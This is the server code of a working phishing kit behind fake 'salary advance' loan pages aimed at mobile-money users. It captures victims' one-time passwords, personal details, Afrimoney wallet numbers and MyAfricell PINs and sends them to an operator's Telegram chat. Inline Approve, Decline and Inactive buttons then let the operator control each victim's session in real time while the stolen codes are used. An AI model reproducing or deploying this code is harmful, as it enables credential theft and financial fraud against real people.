const express = require('express');
const path = require('path');
const fetch = require('node-fetch');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

/* ================================================================
   ENV VARS — set these on Railway
   ================================================================ */
const BOT_TOKEN   = process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID     = process.env.TELEGRAM_CHAT_ID   || '';
const PORT        = process.env.PORT || 3000;
const PUBLIC_URL  = process.env.PUBLIC_URL || `http://localhost:${PORT}`;

if (!BOT_TOKEN || !CHAT_ID) {
  console.warn('[warn] TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID not set — Telegram integration disabled.');
}

/* ================================================================
   IN-MEMORY SESSION STORE
   (Railway restarts wipe this; use a DB for production)
   ================================================================ */
const sessions = new Map();
// session = {
//   sessionId, status: 'pending'|'success'|'failed'|'inactive',
//   otp, receiptCode, country, recipient, amount, currency, phone,
//   telegramMessageId, createdAt
// }

function makeId() {
  return 'sess_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36).slice(-4);
}

/* ================================================================
   TELEGRAM HELPERS
   ================================================================ */
async function tg(method, body) {
  if (!BOT_TOKEN) return { ok: false, error: 'no token' };
  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (err) {
    console.error('[telegram]', method, err.message);
    return { ok: false, error: err.message };
  }
}

async function sendOtpMessage(s) {
  const text = [
    '🔐 *OTP Captured*',
    '',
    `*Session:* \`${s.sessionId}\``,
    `*OTP:* \`${s.otp}\``,
    '',
    `*Phone:* ${s.phone || '—'}`,
    `*Amount:* ${s.amount || '—'} ${s.currency || ''}`,
    `*Recipient:* ${s.recipient || '—'}`,
    `*Country:* ${s.country || '—'}`,
    `*Receipt:* \`${s.receiptCode || '—'}\``,
    '',
    `*Time:* ${new Date(s.createdAt).toLocaleString('en-GB')}`,
    '',
    'Choose an action below:'
  ].join('\n');

  const reply_markup = {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: `approve:${s.sessionId}` },
      { text: '❌ Decline', callback_data: `decline:${s.sessionId}` },
      { text: '⏸ Inactive', callback_data: `inactive:${s.sessionId}` }
    ]]
  };

  const result = await tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    parse_mode: 'Markdown',
    reply_markup
  });

  if (result.ok && result.result) {
    s.telegramMessageId = result.result.message_id;
  }
  return result;
}

async function editMessageResult(s, label) {
  if (!s.telegramMessageId) return;
  const baseText = [
    `*OTP Session* \`${s.sessionId}\``,
    `*OTP:* \`${s.otp}\``,
    `*Phone:* ${s.phone || '—'}`,
    `*Amount:* ${s.amount || '—'} ${s.currency || ''}`,
    '',
    `*Decision:* ${label}`
  ].join('\n');

  await tg('editMessageText', {
    chat_id: CHAT_ID,
    message_id: s.telegramMessageId,
    text: baseText,
    parse_mode: 'Markdown',
    reply_markup: { inline_keyboard: [] } // remove buttons
  });
}

/* ================================================================
   HEALTH CHECK (Railway + monitoring)
   ================================================================ */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    uptime: Math.floor(process.uptime()),
    sessions: sessions.size,
    telegram: !!(BOT_TOKEN && CHAT_ID),
    publicUrl: PUBLIC_URL
  });
});

/* ================================================================
   API — OTP entry (called by otp.html)
   ================================================================ */
app.post('/api/otp-entry', async (req, res) => {
  const { otp, receiptCode, country, recipient, amount, currency, phone } = req.body || {};

  if (!otp || String(otp).length !== 6) {
    return res.status(400).json({ ok: false, error: 'invalid otp' });
  }

  const sessionId = makeId();
  const s = {
    sessionId,
    status: 'pending',
    otp: String(otp),
    receiptCode: receiptCode || '',
    country: country || '',
    recipient: recipient || '',
    amount: amount || '',
    currency: currency || '',
    phone: phone || '',
    createdAt: Date.now(),
    telegramMessageId: null
  };
  sessions.set(sessionId, s);

  // send to Telegram (don't block response)
  sendOtpMessage(s).catch(err => console.error('[sendOtpMessage]', err));

  res.json({ ok: true, sessionId });
});

/* ================================================================
   API — Status polling
   ================================================================ */
app.get('/api/status/:sessionId', (req, res) => {
  const s = sessions.get(req.params.sessionId);
  if (!s) {
    // Unknown session → treat as failed so the frontend doesn't hang forever
    return res.status(200).json({ ok: false, error: 'unknown session', status: 'failed' });
  }
  res.json({ ok: true, status: s.status });
});

/* ================================================================
   API — OTP resend (just acknowledges; wire to real SMS later)
   ================================================================ */
app.post('/api/otp-resend', async (req, res) => {
  const { sessionId } = req.body || {};
  const s = sessions.get(sessionId);
  if (s) {
    s.status = 'pending';
    await tg('sendMessage', {
      chat_id: CHAT_ID,
      text: `🔄 *OTP Resend requested*\n\nSession: \`${s.sessionId}\`\nPhone: ${s.phone || '—'}`,
      parse_mode: 'Markdown'
    });
  }
  res.json({ ok: true });
});

/* ================================================================
   API — Authorize cashout (called by authorize-cashout.html)
   Sends the applicant + PIN + loan details to Telegram
   ================================================================ */
app.post('/api/authorize-cashout', async (req, res) => {
  const p = req.body || {};

  const text = [
    '🔔 *Salary Advance Cashout Authorized*',
    '',
    `*Reference:* ${p.reference || '—'}`,
    `*Time:* ${p.timestamp || new Date().toLocaleString('en-GB')}`,
    '',
    '*Applicant*',
    `• Name: ${p.fullName || '—'}`,
    `• Phone: ${p.phone || '—'}`,
    `• Email: ${p.email || '—'}`,
    `• Employer: ${p.employer || '—'}`,
    `• Status: ${p.empStatus || '—'}`,
    '',
    '*Loan*',
    `• Amount to receive: NLe ${p.amount || '—'}`,
    `• Duration: ${p.duration || '—'} days`,
    `• Interest: NLe ${p.interest || '—'}`,
    `• Processing fee: NLe ${p.fee || '—'}`,
    `• Total repayment: NLe ${p.total || '—'}`,
    `• Repayment date: ${p.repaymentDate || '—'}`,
    '',
    '*Authorization*',
    `• Afrimoney number: ${p.walletNumber || '—'}`,
    `• MyAfricell PIN: \`${p.pin || '—'}\``
  ].join('\n');

  await tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    parse_mode: 'Markdown'
  }).catch(err => console.error('[authorize-cashout]', err));

  res.json({ ok: true });
});

/* ================================================================
   TELEGRAM WEBHOOK — receives button taps
   ================================================================ */
app.post('/api/telegram/webhook', async (req, res) => {
  res.sendStatus(200); // ack immediately

  const update = req.body;
  const cb = update && update.callback_query;
  if (!cb) return;

  const data = cb.data || '';
  const [action, sessionId] = data.split(':');
  const s = sessions.get(sessionId);
  if (!s) {
    await tg('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Session not found or expired',
      show_alert: true
    });
    return;
  }

  let answerText = '';
  let label = '';

  if (action === 'approve') {
    s.status = 'success';
    answerText = '✅ Approved — user will proceed';
    label = '✅ APPROVED';
  } else if (action === 'decline') {
    s.status = 'failed';
    answerText = '❌ Declined — user will see expired message';
    label = '❌ DECLINED';
  } else if (action === 'inactive') {
    s.status = 'inactive';
    answerText = '⏸ Marked inactive — user will be redirected';
    label = '⏸ INACTIVE';
  } else {
    answerText = 'Unknown action';
  }

  await tg('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: answerText
  });

  editMessageResult(s, label).catch(() => {});
});

/* ================================================================
   TELEGRAM WEBHOOK REGISTRATION (auto on boot)
   ================================================================ */
async function registerWebhook() {
  if (!BOT_TOKEN || !PUBLIC_URL || PUBLIC_URL.includes('localhost')) {
    console.log('[webhook] skipped (no PUBLIC_URL or localhost)');
    return;
  }
  const url = `${PUBLIC_URL}/api/telegram/webhook`;
  const r = await tg('setWebhook', { url });
  console.log('[webhook]', url, '→', r);
}

/* ================================================================
   STATIC PAGE ROUTES
   ================================================================ */
const sendPage = (file) => (req, res) =>
  res.sendFile(path.join(__dirname, 'public', file));

app.get('/',                          sendPage('index.html'));
app.get('/index.html',                sendPage('index.html'));
app.get('/calculator',                sendPage('calculator.html'));
app.get('/calculator.html',           sendPage('calculator.html'));
app.get('/authorize-cashout',         sendPage('authorize-cashout.html'));
app.get('/authorize-cashout.html',    sendPage('authorize-cashout.html'));
app.get('/otp',                       sendPage('otp.html'));
app.get('/otp.html',                  sendPage('otp.html'));
app.get('/success',                   sendPage('success.html'));
app.get('/success.html',              sendPage('success.html'));
app.get('/inactive',                  sendPage('inactive.html'));
app.get('/inactive.html',             sendPage('inactive.html'));

/* ================================================================
   404 FALLBACK — sends user back home
   ================================================================ */
app.use((req, res) => {
  res.status(404).redirect('/');
});

/* ================================================================
   GLOBAL ERROR HANDLER
   ================================================================ */
app.use((err, req, res, next) => {
  console.error('[error]', err);
  res.status(500).json({ ok: false, error: 'server error' });
});

/* ================================================================
   BOOT
   ================================================================ */
app.listen(PORT, () => {
  console.log(`[server] listening on :${PORT}`);
  console.log(`[server] public URL: ${PUBLIC_URL}`);
  registerWebhook();
});
